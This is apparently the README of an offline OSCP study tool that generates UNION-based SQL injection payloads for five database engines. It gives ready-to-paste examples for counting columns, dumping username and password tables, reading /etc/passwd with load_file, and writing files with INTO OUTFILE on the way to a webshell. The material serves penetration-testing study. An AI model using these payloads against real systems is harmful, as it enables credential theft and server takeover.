
# UNION SQLi — OSCP Cheat Sheet

A simple, offline, interactive cheat sheet for **UNION-based SQL injection**, built for OSCP students and anyone learning manual SQL injection.

The tool generates ready-to-paste payloads based on your injection context and database engine. It prioritizes the normal exam workflow instead of overwhelming you with hundreds of obscure payloads.

## Features

- Runs entirely in your browser—no server, installation, dependencies, or internet connection required.
- Supports **MySQL, PostgreSQL, SQL Server, Oracle, and SQLite**.
- Generates column-count and position-discovery payloads.
- Handles mixed column types using `NULL` fillers.
- Identifies database, user, and version where supported.
- Enumerates tables, columns, and column types using engine-specific syntax.
- Supports several data-dumping strategies:
  - Direct separate-column dumps
  - All-row concatenated dumps
  - Aggregated single-output dumps
  - Single-row pagination
- Supports MySQL file reads and custom file writes.
- Optional URL encoding for every generated payload.
- Saves your configuration locally in your browser.

## Quick start

1. Download `oscp-union.html`.
2. Open it in Chrome, Firefox, Edge, or another modern browser.
3. Select the target **database engine**.
4. Enter the original parameter **value** and select the appropriate **quote** and **comment** style.
5. Follow the numbered sections from top to bottom.

You do not need to run a local web server. Opening the HTML file directly is enough.

## Exam workflow

### 1. Confirm injection and count columns

Start with the error probe, `ORDER BY`, and the `NULL` column-count payload.

Increase **total columns** until the `NULL` payload succeeds.

Examples of the generated forms:

```sql
' ORDER BY 3 -- -
```

```sql
' UNION SELECT NULL,NULL -- -
```

### 2. Find a usable output position

Expand **Position probes**.

These test integer and string markers one position at a time while using `NULL` everywhere else. This avoids problems with queries containing mixed column types.

For a two-column query, probes include forms such as:

```sql
' UNION SELECT 1,NULL -- -
' UNION SELECT 'a1',NULL -- -
' UNION SELECT NULL,2 -- -
' UNION SELECT NULL,'a2' -- -
```

Set **output column** to the position whose marker appears in the application response.

### 3. Fingerprint and enumerate

Select the correct engine before using these sections.

The engine selector changes:

- Current database and user functions
- Version queries
- Schema enumeration
- String concatenation
- Aggregation
- Row pagination
- Delay payloads

### 4. Dump data

Try the dump strategies in this order:

#### A. Direct separate-column dump

Use this when the number of selected columns equals the UNION column count.

```sql
Accessories' UNION SELECT username,password FROM users-- -
```

This is the simplest option when both positions are visible. The **output column** setting is irrelevant because every position contains real data.

#### B. All-row concatenated dump

Use this when values must be combined into one position.

PostgreSQL-style example:

```sql
Accessories' UNION SELECT NULL,username||'~'||password FROM users-- -
```

MySQL-style example:

```sql
1' UNION SELECT NULL,concat(username,'~',password) FROM users-- -
```

#### C. Aggregated dump

Use aggregation when many rows must be returned through one output position:

- MySQL: `group_concat()`
- PostgreSQL and SQL Server: `string_agg()`
- Oracle: `LISTAGG()`
- SQLite: `group_concat()`

#### D. Single-row dump

Use the row walker if aggregation is unavailable or truncated. Increase **row offset** to retrieve subsequent rows.

### 5. File operations

MySQL file operations are included:

```sql
load_file('/etc/passwd')
```

Custom content can be written as hexadecimal through `INTO OUTFILE`.

Start with a harmless text canary, verify that it was written, then test a PHP canary before attempting a webshell.

MySQL file access can still be restricted by:

- The database account's privileges
- `secure_file_priv`
- Operating-system directory permissions
- AppArmor or SELinux
- A path outside the served webroot

## Settings reference

| Setting | Purpose |
|---|---|
| Engine | Selects the SQL dialect used for generated payloads |
| Value | Original parameter value, such as `1` or `Accessories` |
| Quote | String delimiter used by the vulnerable query |
| Comment | Trailing SQL comment style |
| Operator | `UNION` or `UNION ALL` |
| Total columns | Total number of expressions returned by the original query |
| Output column | Reflected position used for single-output extraction |
| Table | Target table for enumeration or dumping |
| Columns to dump | Comma-separated target columns, such as `username,password` |
| Row offset | Row number used by the single-row walker |
| File to read | Path supplied to MySQL `load_file()` |
| Outfile path | Destination for MySQL custom file writes |
| URL encode | URL-encodes generated payloads before copying |

### Total columns vs. output column

These settings are different:

- **Total columns** is the number of expressions the original query returns.
- **Output column** is the position whose value appears in the page.

For example:

```sql
UNION SELECT 1,2,3
```

If only `2` appears, use:

- Total columns: `3`
- Output column: `2`

Extraction then becomes:

```sql
UNION SELECT NULL,database(),NULL
```

For direct multi-column dumps, output column does not matter.

## Database support

| Engine | Concatenation | Aggregation | Enumeration sources |
|---|---|---|---|
| MySQL | `concat()` | `group_concat()` | `information_schema` |
| PostgreSQL | `||` | `string_agg()` | `information_schema`, normally `public` |
| SQL Server | `+` | `string_agg()` | `information_schema` |
| Oracle | `||` | `LISTAGG()` | `user_tables`, `user_tab_columns`, `dual` |
| SQLite | `||` | `group_concat()` | `sqlite_master`, `pragma_table_info()` |

## Scope and limitations

This project intentionally stays at the OSCP UNION-injection level.

- MySQL file reads and writes are supported; other engines use their respective enumeration and dumping features.
- SQL Server aggregation requires a version supporting `string_agg()`—normally SQL Server 2017 or newer.
- SQLite all-table column mapping is performed one table at a time.
- Advanced WAF bypass chains, out-of-band injection, second-order injection, and full blind extraction are outside the project's scope.
- Some applications may require additional parentheses, alternate comment styles, or application-specific request formatting.
- No tool can guarantee success against every database version and injection context.

## Privacy

The cheat sheet is completely self-contained.

- No analytics
- No external scripts
- No network requests
- No data collection

Configuration is stored in browser `localStorage` so your settings survive reloads. Use **Reset** to restore the defaults.

## Security note

Use this tool only against systems you own or have explicit permission to test.

